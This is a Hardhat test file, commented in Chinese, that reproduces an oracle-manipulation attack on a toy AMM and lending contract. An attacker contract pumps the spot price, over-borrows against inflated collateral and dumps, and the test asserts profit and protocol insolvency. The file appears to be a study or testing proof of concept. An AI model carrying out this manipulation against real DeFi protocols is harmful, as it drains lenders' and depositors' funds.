const { ethers } = require("hardhat");
const assert = require("assert");

describe("Oracle Manipulation PoC（预言机操纵）", function () {
  it("攻击者拉价→抵押→超额借款→砸盘，套利并让协议资不抵债", async function () {
    const [owner, attacker] = await ethers.getSigners();

    // 1. 部署代币
    const Token = await ethers.getContractFactory("Token");
    const tok = await Token.deploy("CollateralToken", "TOK");
    const usd = await Token.deploy("QuoteToken", "USD");
    await tok.waitForDeployment();
    await usd.waitForDeployment();

    // 2. 部署 AMM，seed 1000 TOK + 100000 USD（现货价 100 USD/TOK）
    const AMM = await ethers.getContractFactory("AMM");
    const amm = await AMM.deploy(await tok.getAddress(), await usd.getAddress());
    await amm.waitForDeployment();

    await tok.mint(owner.address, ethers.parseEther("1000"));
    await usd.mint(owner.address, ethers.parseEther("300000"));
    await tok.approve(await amm.getAddress(), ethers.parseEther("1000"));
    await usd.approve(await amm.getAddress(), ethers.parseEther("100000"));
    await amm.seed(ethers.parseEther("1000"), ethers.parseEther("100000"));

    // 3. 部署 Lender，注入 200000 USD 供借贷
    const Lender = await ethers.getContractFactory("Lender");
    const lender = await Lender.deploy(
      await amm.getAddress(),
      await tok.getAddress(),
      await usd.getAddress()
    );
    await lender.waitForDeployment();
    await usd.approve(await lender.getAddress(), ethers.parseEther("200000"));
    await lender.fund(ethers.parseEther("200000"));

    // 4. 给攻击者 200 TOK + 50000 USD
    await tok.mint(attacker.address, ethers.parseEther("200"));
    await usd.mint(attacker.address, ethers.parseEther("50000"));

    // 5. 部署攻击者合约
    const Attacker = await ethers.getContractFactory("OracleAttacker");
    const attackerC = await Attacker.deploy(
      await amm.getAddress(),
      await lender.getAddress(),
      await tok.getAddress(),
      await usd.getAddress()
    );
    await attackerC.waitForDeployment();

    // 把代币转给攻击者合约
    await tok.connect(attacker).transfer(attackerC.target, ethers.parseEther("200"));
    await usd.connect(attacker).transfer(attackerC.target, ethers.parseEther("50000"));

    const before = await usd.balanceOf(attackerC.target);
    const priceBefore = await amm.priceOfTok();
    console.log("[攻击前] 现货价:", ethers.formatEther(priceBefore), "USD/TOK");

    // 6. 执行攻击
    await attackerC.attack(ethers.parseEther("50000"), ethers.parseEther("200"));

    const after = await usd.balanceOf(attackerC.target);
    const priceAfter = await amm.priceOfTok();
    const debt = await lender.debt(attackerC.target);
    const collateral = await lender.collateral(attackerC.target);
    const underwater = await lender.underwater(attackerC.target);

    console.log("[攻击后] 现货价:", ethers.formatEther(priceAfter), "USD/TOK");
    console.log("[攻击后] 攻击者 USD:", ethers.formatEther(after), "(攻击前", ethers.formatEther(before), ")");
    console.log("[攻击后] 协议债务:", ethers.formatEther(debt), "USD，抵押", ethers.formatEther(collateral), "TOK");
    console.log("[攻击后] 资不抵债:", underwater);

    // 攻击者套利成功：USD 比攻击前多
    assert.ok(after > before, "攻击者应通过套利获利");
    // 协议被掏空：债务 > 抵押物现值
    assert.strictEqual(underwater, true, "协议应资不抵债");
    console.log("✓ 复现成功：现货价被操纵 → 超额借款 → 协议资不抵债\n");
  });
});
